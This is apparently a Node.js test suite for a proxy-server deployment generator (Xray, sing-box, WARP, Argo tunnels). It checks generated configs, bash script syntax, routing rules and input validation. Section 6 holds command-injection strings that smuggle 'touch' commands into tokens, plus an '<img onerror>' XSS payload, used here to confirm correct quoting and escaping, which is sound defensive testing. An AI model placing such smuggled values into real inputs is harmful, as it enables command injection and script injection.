// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 VeloxSpace
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { spawnSync } from 'node:child_process';
import vm from 'node:vm';

const require = createRequire(import.meta.url);
const ROOT = path.resolve(import.meta.dirname, '..');
const JS_DIR = path.join(ROOT, 'web', 'js');

for (const rel of [
  'icons.js', 'state.js', 'utils.js', 'validator.js',
  'protocols/registry.js',
  'protocols/xray/reality.js', 'protocols/xray/cdn.js', 'protocols/xray/classic.js',
  'protocols/singbox/quic.js', 'protocols/singbox/reality-tls.js', 'protocols/singbox/edge.js',
  'features/kernel.js', 'features/cert.js', 'features/warp.js', 'features/argo.js', 'features/port-hop.js',
  'generators/cmdline.js', 'generators/node-links.js', 'generators/clash.js',
  'generators/singbox-sub.js', 'generators/aggregate.js', 'generators/sub-server.js', 'generators/bash.js'
]) {
  require(path.join(JS_DIR, rel));
}

const AC = global.AetherCore;

// Resolve a bash for `bash -n`: plain `bash` on Linux/macOS and CI, the
// AETHER_BASH override, Git Bash on Windows, or `wsl bash`. A candidate
// only counts when it actually runs (an empty script must exit 0), so
// the Windows System32 bash.exe stub (WSL launcher without WSL) does
// not pass. When no bash exists at all, the check is skipped with a
// warning instead of failing the suite on a missing tool.
function resolveBash() {
  const candidates = [];
  if (process.env.AETHER_BASH) candidates.push({ cmd: process.env.AETHER_BASH, args: ['-n'] });
  candidates.push({ cmd: 'bash', args: ['-n'] });
  if (process.platform === 'win32') {
    candidates.push({ cmd: 'wsl', args: ['bash', '-n'] });
    candidates.push({ cmd: 'C:\\Program Files\\Git\\bin\\bash.exe', args: ['-n'] });
  }
  for (const c of candidates) {
    const probe = spawnSync(c.cmd, c.args, { input: '', encoding: 'utf8' });
    if (probe.status === 0) return c;
  }
  return null;
}
const BASH = resolveBash();

function lintBashScript(script, label) {
  const lines = script.split(/\r?\n/);
  assert.ok(lines[0].startsWith('#!/'), `${label}: missing shebang`);
  const openHeredocs = [];
  for (const line of lines) {
    if (openHeredocs.length > 0) {
      if (line === openHeredocs[openHeredocs.length - 1]) openHeredocs.pop();
      continue;
    }
    const hd = /<<-?\s*['"]?([A-Za-z0-9_]+)['"]?\s*$/.exec(line);
    if (hd) openHeredocs.push(hd[1]);
  }
  assert.equal(openHeredocs.length, 0, `${label}: unclosed heredoc(s): ${openHeredocs.join(', ')}`);
  assert.ok(!script.includes('warp-svc'), `${label}: warp-svc daemon must not be installed`);
  assert.ok(script.includes('umask 077'), `${label}: private umask missing`);
  if (BASH) {
    const parsed = spawnSync(BASH.cmd, BASH.args, { input: script, encoding: 'utf8' });
    assert.equal(parsed.status, 0, `${label}: bash -n failed: ${parsed.stderr}`);
  } else {
    console.warn(`[WARN] no bash found (set AETHER_BASH); skipping bash -n syntax check for ${label}`);
  }
  for (const delimiter of ['PYSUB', 'PYSUBSRV']) {
    const opener = lines.findIndex((line) => line.includes("<< '" + delimiter + "'"));
    if (opener >= 0) {
      const closer = lines.indexOf(delimiter, opener + 1);
      assert.ok(closer > opener, `${label}: missing ${delimiter} heredoc terminator`);
      const pySource = lines.slice(opener + 1, closer).join('\n');
      const pyCheck = spawnSync('python3', ['-c', 'import ast,sys; ast.parse(sys.stdin.read())'], { input: pySource, encoding: 'utf8' });
      assert.equal(pyCheck.status, 0, `${label}: ${delimiter} Python syntax failed: ${pyCheck.stderr}`);
    }
  }
}

// 1. Zero Emoji check across web UI files
const emojiRe = /[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}]/u;
for (const rel of [
  'web/index.html', 'web/css/tokens.css', 'web/css/layout.css', 'web/css/components.css',
  'web/js/theme.js', 'web/js/rail.js', 'web/js/ui.js', 'web/js/wizard.js', 'web/js/icons.js',
  'web/js/protocols/xray/reality.js', 'web/js/protocols/xray/cdn.js', 'web/js/protocols/xray/classic.js',
  'web/js/protocols/singbox/quic.js', 'web/js/protocols/singbox/reality-tls.js', 'web/js/protocols/singbox/edge.js'
]) {
  const txt = fs.readFileSync(path.join(ROOT, rel), 'utf8');
  assert.ok(!emojiRe.test(txt), `Unexpected emoji found in ${rel}`);
}

// 2. Protocol count
assert.equal(AC.protocols.length, 18, 'Expected 18 total protocols');
assert.equal(AC.getProtosByCore('xray').length, 10, 'Expected 10 Xray protocols');
assert.equal(AC.getProtosByCore('singbox').length, 8, 'Expected 8 Sing-box protocols');

// 3. Presets
for (const presetKey of Object.keys(AC.presets)) {
  AC.state = AC.defaultState();
  AC.applyPreset(presetKey);
  AC.state.serverIp = '203.0.113.10';
  if (presetKey === 'cdn') {
    AC.state.domain = 'cdn.example.com';
    AC.state.features.cert.cfToken = 'dummy-token';
  }
  const diag = AC.validate(AC.state);
  assert.equal(diag.errors.length, 0, `Preset ${presetKey} failed: ${diag.errors.join('; ')}`);
  if (presetKey === 'argo') {
    for (const pid of AC.state.selectedProtocols) {
      assert.equal(Number(AC.state.protoConfig[pid].port), AC.state.features.argo.port, 'Argo preset port mismatch');
    }
  }

  const script = AC.generators.bash.generate(AC.state);
  lintBashScript(script, `preset-${presetKey}`);
  const sbClient = JSON.parse(AC.generators.singboxSub.generate(AC.state));
  assert.ok(!JSON.stringify(sbClient).includes('WARP_PRIVATE_KEY_PLACEHOLDER'));
  assert.ok(Buffer.from(AC.generators.aggregate.generate(AC.state), 'base64').toString('utf8').length > 10);
}

// 4. All 17 combined + Native WARP 11 apps + ipv6_only resolve + ML-KEM-768 + sslip.io + DNAT port hop
AC.state = AC.defaultState();
AC.state.serverIp = '198.51.100.42';
AC.state.domain = 'node.example.com';
AC.state.mlkem768 = true;
AC.state.selectedProtocols = AC.protocols.map((p) => p.id);
AC.state.features.warp.enabled = true;
AC.state.features.warp.mode = 'selective';
AC.state.features.warp.apps = Object.keys(AC.features.warp.APP_RULES);
AC.state.features.warp.googleV6Resolve = true;
AC.state.features.warp.watchdog = true;
AC.state.features.warp.customDomains = 'ipinfo.io,reddit.com';
AC.state.features.portHop.enabled = true;
AC.state.features.portHop.range = '20000-50000';
AC.state.features.argo.enabled = true;
AC.state.features.argo.port = 8880;
AC.state.features.cert.type = 'sslip';

assert.equal(AC.validate(AC.state).errors.length, 0);
const xrSrv = AC.generators.bash.buildXrayServerConfig(AC.state);
assert.equal(xrSrv.inbounds.length, 11); // 10 protocol inbounds + isolated Xray WARP probe
assert.ok(xrSrv.inbounds.some((i) => i.tag === 'warp-probe-in' && i.port === 40001));
assert.equal(xrSrv.inbounds.find((i) => i.tag === 'xr-vless-reality').settings.decryption, '__XR_VLESS_DEC__');
assert.ok(xrSrv.outbounds.some((o) => o.tag === 'warp' && o.protocol === 'wireguard'));
assert.ok(xrSrv.routing.rules.some((r) => r.outboundTag === 'warp' && r.domain && r.domain.includes('domain:openai.com')));

const sbSrv = AC.generators.bash.buildSingboxServerConfig(AC.state);
assert.equal(sbSrv.inbounds.length, 9); // 8 user inbounds + 127.0.0.1:40000 warp-probe-in
assert.ok(sbSrv.inbounds.some((i) => i.tag === 'warp-probe-in' && i.listen_port === 40000));
assert.equal(sbSrv.endpoints.length, 1);
assert.equal(sbSrv.endpoints[0].type, 'wireguard');
assert.ok(sbSrv.route.rules.some((r) => r.action === 'resolve' && r.strategy === 'prefer_ipv6'));
assert.ok(!sbSrv.route.rules.some((r) => r.action === 'resolve' && r.domain_suffix && r.domain_suffix.includes('gstatic.com')), 'Must never hijack gstatic.com to ipv6_only');
assert.ok(sbSrv.route.rules.some((r) => r.outbound === 'warp-out' && r.domain_suffix && r.domain_suffix.includes('netflix.com')));
assert.equal(sbSrv.inbounds.find((i) => i.tag === 'sb-hysteria2').listen, '::');
assert.equal(sbSrv.inbounds.find((i) => i.tag === 'sb-hysteria2').listen_port, 8443);

const allSh = AC.generators.bash.generate(AC.state);
lintBashScript(allSh, 'all-17');
assert.ok(allSh.includes('api.cloudflareclient.com/v0a2158/reg'), 'Direct Cloudflare WARP API reg');
assert.ok(allSh.includes('ac-warp-watchdog'), 'WARP watchdog service');
assert.ok(allSh.includes('sslip.io'), 'sslip.io auto cert');
assert.ok(allSh.includes('DNAT --to-destination'), 'DNAT UDP port hopping');
assert.ok(allSh.includes('xray vlessenc'), 'ML-KEM-768 keygen');
assert.ok(!allSh.includes('cat > /usr/local/bin/aether'), 'Must never overwrite canonical server/aether-cli.sh');
assert.ok(!allSh.includes('tr -dc "a-f0-9" </dev/urandom | head'), 'Must avoid /dev/urandom SIGPIPE under pipefail');
assert.ok(!allSh.includes('yes | wgcf'), 'Must avoid yes|wgcf SIGPIPE under pipefail');

// Check Argo http2 & quic protocol switch
AC.state.features.argo.protocol = 'quic';
const quicSh = AC.generators.bash.generate(AC.state);
assert.ok(quicSh.includes('--protocol quic'), 'Argo must emit --protocol quic when selected');

// Check TUIC link uses primary port (not portHop range) and XHTTP Clash + Naive Sing-box
const linksAll = AC.generators.nodeLinks.generate(AC.state);
const tuicLink = linksAll.find((x) => x.id === 'sb-tuic').link;
assert.ok(tuicLink.includes(':9443?'), 'TUIC link must output primary port 9443');
const clashYamlAll = AC.generators.clash.generate(AC.state);
assert.ok(clashYamlAll.includes('network: xhttp'), 'Clash must include XHTTP');
assert.ok(clashYamlAll.includes('xhttp-opts:'), 'Clash must include xhttp-opts');
const sbClientAll = JSON.parse(AC.generators.singboxSub.generate(AC.state));
assert.ok(sbClientAll.outbounds.some((o) => o.type === 'naive'), 'Sing-box client must include naive outbound');

// 5. All WARP modes
for (const mode of ['selective', 'ipv4_warp', 'ipv6_warp', 'all', 'custom']) {
  AC.state.features.warp.mode = mode;
  AC.state.features.warp.customDomains = 'example.org';
  const sb = AC.generators.bash.buildSingboxServerConfig(AC.state);
  const xr = AC.generators.bash.buildXrayServerConfig(AC.state);
  if (mode === 'all') {
    assert.equal(sb.route.final, 'warp-out');
    assert.ok(xr.routing.rules.some((r) => r.outboundTag === 'warp' && r.network === 'tcp,udp'));
  } else if (mode === 'ipv4_warp') {
    assert.ok(sb.route.rules.some((r) => r.ip_cidr && r.ip_cidr.includes('0.0.0.0/0')));
  } else if (mode === 'ipv6_warp') {
    assert.ok(sb.route.rules.some((r) => r.ip_cidr && r.ip_cidr.includes('::/0')));
  } else {
    assert.ok(sb.route.rules.some((r) => r.outbound === 'warp-out' && r.domain_suffix && r.domain_suffix.length > 0));
  }
}

// 6. Round-trip AC_CFG import & AetherCore AC_PROTOS env import
// Shell quoting must preserve hostile-looking text as data, not command syntax.
assert.equal(AC.shellQuote("x'$(touch /tmp/should-not-run)"), "'x'\"'\"'$(touch /tmp/should-not-run)'");
assert.equal(AC.escapeHtml('<img src=x onerror=alert(1)> & \"'), '&lt;img src=x onerror=alert(1)&gt; &amp; &quot;');
const subServerSource = fs.readFileSync(path.join(JS_DIR, 'generators/sub-server.js'), 'utf8');
const wizardSource = fs.readFileSync(path.join(JS_DIR, 'wizard.js'), 'utf8');
const uiSource = fs.readFileSync(path.join(JS_DIR, 'ui.js'), 'utf8');
assert.ok(wizardSource.includes("var subScheme = hasCaCert ? 'https' : 'http'"), 'Step 5 subscription links must be HTTPS for CA certs, HTTP for self-signed');
assert.ok(!wizardSource.includes("var subScheme = 'https'"), 'Step 5 must not hard-code HTTPS for self-signed');
assert.ok(uiSource.includes('proto-search') || fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8').includes('id="proto-search"'), 'Protocol search must be available');
assert.ok(!subServerSource.includes('Access-Control-Allow-Origin'), 'Subscription server must not expose wildcard CORS');
assert.ok(subServerSource.includes('Strict-Transport-Security'), 'Subscription server must send HSTS');
assert.ok(subServerSource.includes('if os.path.exists("/etc/aethercore/cert_domain") and os.path.exists(cert_file) and os.path.exists(key_file):'), 'Sub server HTTPS must be gated on cert_domain (CA certs only); self-signed serves HTTP');
assert.ok(!subServerSource.includes('refusing plaintext subscription service'), 'Sub server must not refuse the self-signed HTTP fallback (Throne/SFW/Clash cannot fetch self-signed HTTPS subscriptions)');
assert.ok(subServerSource.includes('URL path carries the bearer token'), 'Subscription request paths must not be logged');

const shortcutState = AC.defaultState();
shortcutState.shortcut = 'warp selective';
assert.ok(AC.generators.cmdline.generate(shortcutState).endsWith(' warp selective'), 'WARP shortcut must use the supported selective mode');
shortcutState.shortcut = 'warp ai_stream';
assert.ok(!AC.generators.cmdline.generate(shortcutState).endsWith(' warp ai_stream'), 'Unsupported ai_stream shortcut must never be emitted');

const hostileState = AC.defaultState();
hostileState.serverIp = '203.0.113.10';
hostileState.domain = 'node.example.com';
hostileState.selectedProtocols = ['xr-vmess-ws'];
hostileState.features.cert.type = 'acme';
hostileState.features.cert.provider = 'cf';
hostileState.features.cert.cfToken = "token'; touch /tmp/aethercore-pwned; echo '";
hostileState.features.argo.enabled = true;
hostileState.features.argo.type = 'fixed';
hostileState.features.argo.domain = 'tunnel.example.com';
hostileState.features.argo.token = "jwt'; touch /tmp/aethercore-pwned; echo '";
AC.ensureAllProtoDefaults(hostileState);
const hostileScript = AC.generators.bash.generate(hostileState);
assert.ok(hostileScript.includes("export CF_Token='token'\"'\"'; touch /tmp/aethercore-pwned; echo '\"'\"''" ) || hostileScript.includes("export CF_Token=" + AC.shellQuote(hostileState.features.cert.cfToken)), 'CF token must be shell-quoted as data');
const hostileParse = spawnSync('bash', ['-n'], { input: hostileScript, encoding: 'utf8' });
assert.equal(hostileParse.status, 0, `hostile credential script must remain valid shell: ${hostileParse.stderr}`);

const cmd = AC.generators.cmdline.generate(AC.state);
AC.state = AC.defaultState();
assert.equal(AC.generators.cmdline.importCommand(cmd).ok, true);
assert.equal(AC.state.selectedProtocols.length, 18);
assert.equal(AC.state.features.warp.enabled, true);

const impEnv = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:20001,sb-hysteria2:20002" AC_WARP="selective" AC_SUB="25500" AC_HOP="20000-50000"');
assert.equal(impEnv.ok, true);
assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2']);
assert.equal(AC.state.protoConfig['xr-vless-reality'].port, 20001);
assert.equal(AC.state.protoConfig['sb-hysteria2'].port, 20002);
assert.equal(AC.state.features.warp.enabled, true);
assert.equal(AC.state.features.portHop.enabled, true);

// 7. Static script lint
lintBashScript(fs.readFileSync(path.join(ROOT, 'install.sh'), 'utf8'), 'install.sh');
lintBashScript(fs.readFileSync(path.join(ROOT, 'server', 'aether-cli.sh'), 'utf8'), 'aether-cli.sh');

// 8. SPDX / Copyright headers & zero legacy-string hygiene check
const spdxTargets = ['install.sh', 'server/aether-cli.sh', 'server/apply_cfg.py', 'tests/verify.mjs'];
(function collectJs(dir) {
  for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, ent.name);
    if (ent.isDirectory()) collectJs(full);
    else if (ent.name.endsWith('.js')) spdxTargets.push(path.relative(ROOT, full).replace(/\\/g, '/'));
  }
})(JS_DIR);
for (const rel of spdxTargets) {
  const txt = fs.readFileSync(path.join(ROOT, rel), 'utf8');
  assert.ok(txt.includes('SPDX-License-Identifier: GPL-3.0-only'), `Missing SPDX header in ${rel}`);
  assert.ok(txt.includes('Copyright (C) 2026 VeloxSpace'), `Missing Copyright header in ${rel}`);
}
const forbiddenRe = new RegExp(['argos' + 'bx', 'PF_' + 'CFG', 'yong' + 'ge', 'vl' + 'pt', 'hy' + 'pt', 'prox' + 'forge'].join('|'), 'i');
for (const rel of [...spdxTargets, 'README.md', 'SECURITY.md', 'CHANGELOG.md', 'web/index.html']) {
  const txt = fs.readFileSync(path.join(ROOT, rel), 'utf8');
  assert.ok(!forbiddenRe.test(txt), `Forbidden legacy identifier found in ${rel}`);
}

// 9. Foolproof validation, thorough cleanup & Argo VMess TLS auto-toggle
const badState = AC.defaultState();
badState.serverIp = 'http://1.2.3.4:80';
badState.domain = 'https://bad-domain.com/';
badState.features.argo.enabled = true;
badState.features.argo.type = 'fixed';
badState.features.argo.domain = 'bad domain';
badState.features.argo.token = 'cloudflared tunnel run abc';
badState.features.portHop.enabled = true;
badState.features.portHop.range = '10000-50000';
badState.selectedProtocols.push('sb-tuic');
badState.protoConfig['sb-tuic'] = { port: 19000 };
const badDiag = AC.validate(badState);
assert.ok(badDiag.errors.some((e) => e.includes('公网 IP')), 'Expected invalid serverIp error');
assert.ok(badDiag.errors.some((e) => e.includes('绑定域名')), 'Expected invalid domain error');
assert.ok(badDiag.errors.some((e) => e.includes('Argo 固定域名')), 'Expected invalid Argo domain error');
assert.ok(badDiag.errors.some((e) => e.includes('Argo Tunnel Token')), 'Expected invalid Argo token error');

const vmState = AC.defaultState();
vmState.selectedProtocols = ['xr-vmess-ws', 'sb-vmess-ws'];
vmState.protoConfig['xr-vmess-ws'] = { port: 8880, uuid: AC.uuid(), path: '/vmws' };
vmState.protoConfig['sb-vmess-ws'] = { port: 8881, uuid: AC.uuid(), path: '/sbvm' };
vmState.features.argo.enabled = true;
vmState.features.argo.port = 8880;
const xrOn = AC.generators.bash.buildXrayServerConfig(vmState);
const sbOn = AC.generators.bash.buildSingboxServerConfig(vmState);
assert.equal(xrOn.inbounds[0].streamSettings.security, 'none', 'xr-vmess-ws must strip TLS on Argo port');
assert.ok(sbOn.inbounds[0].tls && sbOn.inbounds[0].tls.enabled === true, 'sb-vmess-ws off Argo port keeps TLS');

vmState.features.argo.enabled = false;
vmState.features.warp.enabled = false;
vmState.features.portHop.enabled = false;
const xrOff = AC.generators.bash.buildXrayServerConfig(vmState);
const sbOff = AC.generators.bash.buildSingboxServerConfig(vmState);
assert.equal(xrOff.inbounds[0].streamSettings.security, 'tls', 'xr-vmess-ws must restore TLS when Argo is OFF');
assert.ok(sbOff.inbounds[0].tls && sbOff.inbounds[0].tls.enabled === true, 'sb-vmess-ws must restore TLS when Argo is OFF');

const cleanupSh = AC.generators.bash.generate(vmState);
lintBashScript(cleanupSh, 'cleanup-off');
assert.ok(cleanupSh.includes('cleanup_port_hop'), 'Must always clean previous port-hop DNAT rules');
assert.ok(cleanupSh.includes('systemctl disable --now ac-argo'), 'Must cleanly stop ac-argo when disabled');
assert.ok(cleanupSh.includes('systemctl disable --now ac-warp-watchdog'), 'Must cleanly stop ac-warp-watchdog when disabled');
assert.ok(cleanupSh.includes('opened_ports.txt'), 'Must track & clean previously opened firewall ports');

const indexHtml = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
assert.ok(indexHtml.includes('width="16" height="15"'), 'Footer logo PNG must declare explicit HTML size');
assert.ok(indexHtml.includes('width="14" height="14"'), 'Footer social SVGs must declare explicit HTML size');

assert.ok(allSh.includes('ac-argo-sync.sh'), 'Temp Argo must install boot domain sync hook');
assert.ok(allSh.includes('vars.json'), 'Sub server must save vars.json for Argo refresh');

const xhttpUdpIb = xrSrv.inbounds.find((i) => i.tag === 'xr-xhttp-udp');
assert.equal(xhttpUdpIb.streamSettings.network, 'xhttp', 'XHTTP-UDP must be an XHTTP inbound');
assert.equal(xhttpUdpIb.streamSettings.security, 'tls', 'XHTTP-UDP must be TLS');
assert.ok(xhttpUdpIb.streamSettings.finalmask && xhttpUdpIb.streamSettings.finalmask.quicParams && xhttpUdpIb.streamSettings.finalmask.quicParams.congestion === 'force-brutal', 'XHTTP-UDP must carry finalmask quicParams force-brutal (v10 restored UDP/H3; v7 wrongly deleted it as TCP)');
assert.deepEqual(xhttpUdpIb.streamSettings.tlsSettings.alpn, ['h3'], 'XHTTP-UDP TLS must advertise alpn h3');
assert.ok(xhttpUdpIb.sniffing.destOverride.includes('quic'), 'XHTTP-UDP sniffing must cover quic');
const xhttpTcpPlain = AC.getProto('xr-xhttp-tls').buildInbound({ port: 8444, uuid: AC.uuid(), security: 'none', path: '/x' }, AC.defaultState());
assert.equal(xhttpTcpPlain.streamSettings.security, 'none', 'XHTTP-TCP none mode must disable TLS');
const grpcArgoState = AC.defaultState();
grpcArgoState.features.argo.enabled = true; grpcArgoState.features.argo.port = 2083;
assert.equal(AC.getProto('xr-vless-grpc').supportsArgo, false, 'gRPC must not be offered as an Argo carrier (tunnel gRPC is a known hard problem: 502 over h2c)');
assert.equal(AC.getProto('xr-vless-grpc').buildInbound({ port: 2083, uuid: AC.uuid(), serviceName: 'acgrpc' }, grpcArgoState).streamSettings.security, 'tls', 'gRPC inbound keeps TLS even when the Argo port matches, because it is never an Argo target');

const sslipState = AC.defaultState();
sslipState.serverIp = '198.51.100.42';
sslipState.domain = '';
sslipState.features.cert.type = 'sslip';
assert.ok(AC.getProto('sb-hysteria2').buildLink({ port: 8443, password: 'pw' }, sslipState).includes('sni=198-51-100-42.sslip.io'), 'sslip.io without custom domain must use dashed sslip.io SNI');
assert.ok(AC.getProto('xr-trojan').buildLink({ port: 2096, password: 'pw' }, sslipState).includes('sni=198-51-100-42.sslip.io'), 'Trojan must align sslip.io SNI');
assert.ok(AC.getProto('sb-anytls').buildLink({ port: 10443, password: 'pw' }, sslipState).includes('sni=198-51-100-42.sslip.io'), 'AnyTLS must align sslip.io SNI');
assert.ok(AC.getProto('sb-naive').buildLink({ port: 12443, username: 'u', password: 'pw' }, sslipState).includes('@198-51-100-42.sslip.io:12443'), 'Naive must use sslip.io hostname');

const tempArgoXhttp = AC.defaultState();
tempArgoXhttp.selectedProtocols = ['xr-xhttp-tls'];
tempArgoXhttp.protoConfig['xr-xhttp-tls'] = { port: 8444, uuid: AC.uuid() };
tempArgoXhttp.features.argo.enabled = true;
tempArgoXhttp.features.argo.type = 'temp';
tempArgoXhttp.features.argo.port = 8444;
assert.ok(AC.validate(tempArgoXhttp).errors.some((e) => e.includes('不支持临时 Argo')), 'Temp Argo must block XHTTP');

const multiArgoPick = AC.defaultState();
multiArgoPick.domain = 'direct.example.com';
multiArgoPick.selectedProtocols = ['xr-xhttp-tls', 'xr-vless-grpc', 'xr-vmess-ws'];
multiArgoPick.protoConfig['xr-xhttp-tls'] = { port: 8444, uuid: AC.uuid() };
multiArgoPick.protoConfig['xr-vless-grpc'] = { port: 2083, uuid: AC.uuid() };
multiArgoPick.protoConfig['xr-vmess-ws'] = { port: 2053, uuid: AC.uuid() };
multiArgoPick.features.argo.enabled = true;
multiArgoPick.features.argo.type = 'fixed';
multiArgoPick.features.argo.domain = 'argo.example.com';
multiArgoPick.features.argo.token = 'eyJhIjoiMTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM0In0=';
multiArgoPick.features.argo.targetProto = 'xr-vmess-ws';
const multiPickDiag = AC.validate(multiArgoPick);
assert.equal(multiPickDiag.errors.length, 0);
const multiXr = AC.generators.bash.buildXrayServerConfig(multiArgoPick);
assert.equal(multiXr.inbounds.find((i) => i.tag === 'xr-vmess-ws').streamSettings.security, 'none', 'Chosen Argo target strips TLS');
assert.equal(multiXr.inbounds.find((i) => i.tag === 'xr-vless-grpc').streamSettings.security, 'tls', 'gRPC keeps TLS: it is not an Argo target any more');
assert.equal(multiXr.inbounds.find((i) => i.tag === 'xr-xhttp-tls').streamSettings.security, 'tls', 'Unselected XHTTP keeps TLS');

// Muse checks: invalid UUID must be rejected; AC_PROTOS with AC_ARGO must restore targetProto & argo.port
const badUuidState = AC.defaultState();
badUuidState.selectedProtocols = ['xr-vless-reality'];
badUuidState.protoConfig['xr-vless-reality'] = { port: 443, uuid: 'not-a-valid-uuid' };
assert.ok(AC.validate(badUuidState).errors.some((e) => e.includes('UUID 格式无效')), 'Invalid UUID must trigger validation error');

assert.equal(AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444,sb-vmess-ws:18880" AC_ARGO="temp"').ok, true);
assert.equal(AC.state.features.argo.enabled, true);
assert.equal(AC.state.features.argo.targetProto, 'sb-vmess-ws', 'AC_PROTOS import must auto-select eligible WS targetProto under Temp Argo');
assert.equal(AC.state.features.argo.port, 18880, 'AC_PROTOS import must sync argo.port to restored targetProto port');

for (const rel of ['web/index.html', 'README.md', 'CHANGELOG.md', 'SECURITY.md']) {
  const buf = fs.readFileSync(path.join(ROOT, rel));
  assert.ok(!buf.includes(0) && !buf.toString('utf8').includes('\uFFFD'), `UTF-8 integrity check failed for ${rel}`);
}

const applyPy = fs.readFileSync(path.join(ROOT, 'server', 'apply_cfg.py'), 'utf8');
assert.ok(!applyPy.includes('exec bash'), 'apply_cfg.py must not write self-overwriting bash bootstrap');
assert.ok(applyPy.includes('ensure_node_and_js'), 'apply_cfg.py must install node and js modules before writing deploy.sh');

// Pure VPS IP addressing + sslip SNI separation + Argo Temp/Fixed naming + selfsign/fullchain hardening
assert.ok(AC.getProto('xr-vless-reality').buildLink({ port: 443, uuid: AC.uuid(), sni: 'www.apple.com', shortId: 'abcd1234', flow: 'xtls-rprx-vision' }, sslipState).includes('@198.51.100.42:443?'), 'Direct Reality address must remain VPS IP under sslip.io');
const hy2Sslip = AC.getProto('sb-hysteria2').buildLink({ port: 8443, password: 'pw' }, sslipState);
assert.ok(hy2Sslip.includes('@198.51.100.42:8443?') && hy2Sslip.includes('sni=198-51-100-42.sslip.io'), 'Hysteria2 address must stay VPS IP while SNI uses sslip.io');
assert.ok(allSh.includes('fullchain.pem'), 'Subscription HTTPS server must prefer fullchain.pem');
assert.ok(!allSh.includes('"VPS_IP": os.environ.get("CERT_DOM")'), 'sub-server must not overwrite VPS_IP with CERT_DOM');
assert.ok(allSh.includes('-j RETURN'), 'Port-hop must exempt active UDP primary ports with RETURN');

const selfSignState = AC.defaultState();
selfSignState.selectedProtocols = ['xr-vless-grpc', 'xr-vless-ws', 'sb-vmess-ws'];
selfSignState.features.cert.type = 'selfsign';
selfSignState.features.argo.enabled = true;
selfSignState.features.argo.type = 'temp';
selfSignState.features.argo.targetProto = 'sb-vmess-ws';
selfSignState.features.argo.port = 8880;
const selfLinks = AC.generators.nodeLinks.generate(selfSignState);
assert.ok(selfLinks.find((x) => x.id === 'xr-vless-grpc').link.includes('&pcs=__CERT_SHA256__'), 'gRPC must pin the cert fingerprint with pcs= under selfsign (Xray v26 removed allowInsecure)');
const sbVmJson = JSON.parse(AC.base64Decode(selfLinks.find((x) => x.id === 'sb-vmess-ws').link.slice(8)));
assert.ok(sbVmJson.ps.endsWith('-Argo-Temp'), 'Temp Argo node name must end with -Argo-Temp');

selfSignState.features.argo.type = 'fixed';
selfSignState.features.argo.domain = 'argo.example.com';
selfSignState.features.argo.targetProto = 'xr-vless-ws';
selfSignState.features.argo.port = 8881;
const fixedLinks = AC.generators.nodeLinks.generate(selfSignState);
assert.ok(fixedLinks.find((x) => x.id === 'xr-vless-ws').link.includes('-Argo-Fixed'), 'Fixed Argo node name must include -Argo-Fixed');


// 10. v2: self-signed must connect on every TLS protocol, XHTTP sing-box
// clients must exist, aggregate must match the dynamic subscription,
// subscription server must serve HTTPS on any cert, cert reuse + cache.
const v2State = AC.defaultState();
v2State.serverIp = '198.51.100.42';
v2State.features.cert.type = 'selfsign';
v2State.selectedProtocols = AC.protocols.map((p) => p.id);
const v2Links = AC.generators.nodeLinks.generate(v2State);
const v2Clash = AC.generators.clash.generate(v2State);
const v2Sb = JSON.parse(AC.generators.singboxSub.generate(v2State));
// Every TLS protocol's link / Clash / sing-box client must carry the
// self-signed allowance (Reality / SS2022 / Socks5 use no cert).
for (const pid of ['xr-trojan', 'xr-vless-grpc', 'xr-vless-ws', 'xr-vmess-ws', 'xr-xhttp-tls', 'xr-xhttp-udp', 'sb-hysteria2', 'sb-tuic', 'sb-anytls', 'sb-vmess-ws']) {
  const link = v2Links.find((x) => x.id === pid).link;
  // VMess links are base64 JSON: the allowance lives in the decoded object.
  // Xray VLESS links pin the cert fingerprint (pcs=) since v8 — Xray v26
  // removed allowInsecure; Trojan/VMess/sing-box paths keep their own.
  const linkText = link.startsWith('vmess://') ? AC.base64Decode(link.slice(8)) : link;
  assert.ok(linkText.includes('allowInsecure') || linkText.includes('allowInsecure=1') || linkText.includes('insecure=1') || linkText.includes('allow_insecure=1') || linkText.includes('pcs=__CERT_SHA256__'), `${pid} link must allow self-signed cert`);
  assert.ok(v2Clash.includes('skip-cert-verify: true'), `Clash must skip cert verify for ${pid} under selfsign`);
}
// v10: sing-box has no xhttp transport in any version, so XHTTP nodes
// must be absent from the sing-box subscription entirely — emitting one
// rejects the whole config ("unknown transport type: xhttp", SFW 1.14.8).
// They stay in the links (Throne Xray core) and the Clash subscription.
assert.ok(!v2Sb.outbounds.some((o) => o.tag && o.tag.includes('XR-XHTTP-TLS')), 'Sing-box client must not include XR-XHTTP-TLS (no xhttp transport in sing-box)');
assert.ok(!v2Sb.outbounds.some((o) => o.tag && o.tag.includes('XR-XHTTP-UDP')), 'Sing-box client must not include XR-XHTTP-UDP (no xhttp transport in sing-box)');
assert.ok(!v2Sb.outbounds.some((o) => o.tag && o.tag.includes('XR-XHTTP-Reality')), 'Sing-box client must not include XR-XHTTP-Reality (no xhttp transport in sing-box)');
// v8: Naive is not generated at all under self-signed (its TLS stack has
// no insecure option; sing-box rejects tls.insecure on a naive outbound).
assert.ok(!v2Sb.outbounds.some((o) => o.type === 'naive'), 'Sing-box client must not include a naive outbound under self-signed');
// Panel aggregate must not leak placeholders when the server IP is known.
const v2Agg = Buffer.from(AC.generators.aggregate.generate(v2State), 'base64').toString('utf8');
assert.ok(!v2Agg.includes('VPS_IP'), 'Panel aggregate must not contain VPS_IP when serverIp is set');
assert.ok(!v2Agg.includes('__CERT_DOMAIN__'), 'Panel aggregate must not contain __CERT_DOMAIN__');
// Generated deploy script: cert reuse guard, HTTPS on any cert, robust sub server.
const v2Sh = AC.generators.bash.generate(v2State);
assert.ok(v2Sh.includes('Reusing existing valid'), 'Deploy script must reuse an existing valid certificate instead of re-issuing');
assert.ok(v2Sh.includes('-checkend 604800'), 'Cert reuse must require at least 7 days of validity');
assert.ok(v2Sh.includes('subscription token not ready'), 'Sub server must return a readable 503 when the token is not ready');
